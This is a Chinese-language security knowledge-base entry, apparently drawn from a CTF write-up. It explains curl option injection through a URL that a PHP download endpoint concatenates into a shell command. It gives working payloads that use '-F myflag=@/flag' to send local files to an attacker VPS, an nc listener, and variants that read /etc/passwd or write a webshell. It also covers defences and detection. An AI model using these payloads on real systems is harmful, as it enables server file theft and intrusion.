---
id: web-generic-command-injection-curl-url-option-injection-f-upload-file
title: URL 拼进 shell 的 curl 命令时用空格注入 curl 选项：-F myflag=@/flag 把本地文件外带，尾部保留 .jpg 过图片后缀校验
type: scenario
domain: web
path: web/generic
technique: curl-url-shell-option-injection-f-form-upload-exfil
tags:
- web
- command-injection
- argument-injection
- curl
- php
- file-exfil
- ssrf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1308
  verified_at: '2026-12-15T20:57:30+08:00'
  notes: 已对照原文与图03-05核对（curl User-Agent、+ 变空格注入 -d 触发 POST、-F myflag=@/flag multipart 回传 flag、.jpg 后缀保持在末参）；未复跑。未验证点：后端 shell 拼接形态为原文按行为推断。
url: /docs/web/generic/web-generic-command-injection-curl-url-option-injection-f-upload-file/
draft: false
kb_aliases:
- curl 选项注入
- -F myflag=@/flag
- curl 参数注入外带文件
- URL 空格注入 curl 参数
- -d 判定 POST 证明命令执行
- curl -F @file exfil
---

## 一句话结论

某下载/抓取功能 `download.php?f=<URL>` 禁用 `file://`（提示 scheme error!）但后端是把用户 URL 拼进 shell 的 curl 命令（`system("curl $f")` 一类）。URL 查询串里的 `+` 被 PHP 解码为空格后成为 shell 参数分隔符，可在 URL 后追加任意 curl 选项：`http://VPS/index.php+-F+myflag=@/flag+-F+x=x.jpg` 让服务端 curl 以 multipart 形式把本地 `/flag` 的内容上传到攻击者 VPS；末尾的 `x=...jpg` 还让整个参数值保持 `.jpg` 结尾通过图片后缀校验。先用 `-d` 观察 VPS 收到 POST 即可确认命令执行成立。

## 原理

- **入口与初判**：`download.php?f=http://.../portfolio-1.jpg` 正常下载图片。先试 `f=file:///flag%23.jpg` 返回 `scheme error!`——后端禁了 file 协议，但 http(s) 可用；用自己 VPS 抓请求，日志里 `User-Agent: curl/7.35.0` 说明后端由 curl 访问我们的 URL（而不是浏览器或其它 HTTP 库）。
- **命令拼接与空格**：后端很可能是字符串拼接后执行 curl 命令。URL 的 query 值里 `+` 会被 PHP `$_GET` 解码成空格：`f=http://VPS/index.php+-d+x%23.jpg` 解码即 `http://VPS/index.php -d x#.jpg`。shell 按空白切分参数，第一段是 URL，后面变成 curl 的 `-d x#.jpg` 选项——VPS 收到的是 `POST /index.php`（body `x#.jpg`），由此证实「URL 被当命令行字符串」而非 libcurl API。
- **外带本地文件**：curl 的 `-F name=@file` 会读取本地文件并以 multipart/form-data 表单字段上传。构造 `f=http://VPS/index.php -F myflag=@/flag -F x=x.jpg`，curl 执行即为：向 VPS POST，表单字段 myflag 的文件内容=`/flag` 的内容；`-F x=x.jpg` 是最后一个参数，使 PHP 拿到的整串 f 仍以 `.jpg` 结尾，通过后端的图片后缀检查（同理 `%23.jpg` 用于把后缀藏在 fragment 中过检查）。
- **为什么成立**：URL 只经过协议/后缀的字符串检查，未做 shell 转义也未用参数数组；`+`→空格（PHP query 解码）提供的分隔能力让「用户数据」变成「curl 选项」，属于命令行选项注入/参数注入。注意 `#` 出现在单词中间时 shell 不当注释（所以 `-d x#.jpg` 的 `#.jpg` 是字面量）。
- **危害**：任意 curl 选项（`-F @file` 外带任意本地文件、`-o` 写文件、`--data-binary @/flag` POST 文件内容、`-T` PUT 上传等），可读服务器任意文件甚至进一步攻击。

## 触发条件

- 后端把用户提供的 URL 以 shell 字符串形式拼进 curl 命令（`system`/`exec`/反引号/popen），如下载、抓图、预览、拨测功能。
- URL 参数值的空白（`+` 或 `%20`）可到达 shell 参数解析层（PHP `$_GET` 会把 `+` 解为空格）。
- 存在基于字符串的后缀（如必须 jpg/png 结尾）或协议检查——可通过把 `.jpg` 放进末尾选项参数/`#` fragment 满足。
- 服务器装有 curl，攻击者控制可回连的 VPS（接收 -F 上传）。
- 若后端用 `curl_exec()`/libcurl API 而非 shell，则本手法不成立。

## 利用步骤

1. 探测：`f=http://VPS/a.jpg`，VPS 侧 `nc -lvp 8888` 观察到请求头 `User-Agent: curl/7.35.0` → 后端走 curl。
2. 确认可注入：`f=http://VPS/index.php+-d+x%23.jpg`；VPS 收到 `POST /index.php`、`Content-Type: application/x-www-form-urlencoded`、body `x#.jpg` → 空格解析成功、命令执行成立（同时 `%23.jpg` 让参数以 .jpg 结尾过校验）。
3. 读文件：`f=http://VPS/index.php+-F+myflag=@/flag+-F+x=x.jpg`，VPS 收到 multipart 表单字段 `myflag`（filename="flag"）的内容即 flag。
4. 可换 `--data-binary @/flag`、`-o /tmp/...`、`-F file=@/etc/passwd` 等其它选项。

## PoC

```http
GET /download.php?f=http://VPS/index.php+-F+myflag=@/flag+-F+x=x.jpg HTTP/1.1
Host: target
```

VPS 侧（`nc -lvp 8888`）收到：

```http
POST /index.php HTTP/1.1
User-Agent: curl/7.35.0
Content-Type: multipart/form-data; boundary=------------------------0e0050909a17a543

--------------------------0e0050909a17a543
Content-Disposition: form-data; name="myflag"; filename="flag"
Content-Type: application/octet-stream

flag{...}
--------------------------0e0050909a17a543
Content-Disposition: form-data; name="x"
```

（命令注入确认请求：`f=http://VPS/index.php+-d+x%23.jpg` → 收到 `POST /index.php`，body 为 `x#.jpg`。）

## 变体与关联

- 同类“用户数据进入命令行选项位”的注入：dig 参数注入 `-f/flag` 读文件见 [[ctf-web-dig-type-argument-injection-f-read-file]]；GraphQL importPaste 把 host/port/path 拼进 curl 造成 shell 命令注入见 [[web-generic-graphql-importpaste-command-injection]]。
- 若后端用 libcurl/`curl_exec()`（不经 shell）则无选项注入面，只能打协议解析/重定向类 SSRF 绕过，如 [[web-generic-ssrf-curl-redirect-protocol-surface-suffix-whitelist-bypass]]。
- 变体：空格可用 `%09`(tab)、`${IFS}` 等替代；无回连时可用 `-o /var/www/html/x.php` 写文件或 DNS 外带；外带文件也可用 `--data-binary @/flag`、`-T /flag`。
- 后缀检查也可用 `#.jpg` fragment 形式满足（原文上题同款 `%23.jpg`）。

## 检测与防御

- 禁止 shell 拼接：用 `escapeshellarg()`、或以参数数组 `proc_open(['curl', $url])`/curl API 调用并加 `--` 终止选项解析。
- 对用户 URL 做 `parse_url` 严格校验（仅 http/https + 固定主机白名单），拒绝空白、控制字符与 `-` 开头输入。
- 检测：参数值含空格/`+` 后接 `-d`、`-F`、`-o`、`--data-binary` 等 curl 选项；服务进程向陌生 VPS 发起带 multipart 的 POST；`curl` 命令行参数含 `@` 文件引用。
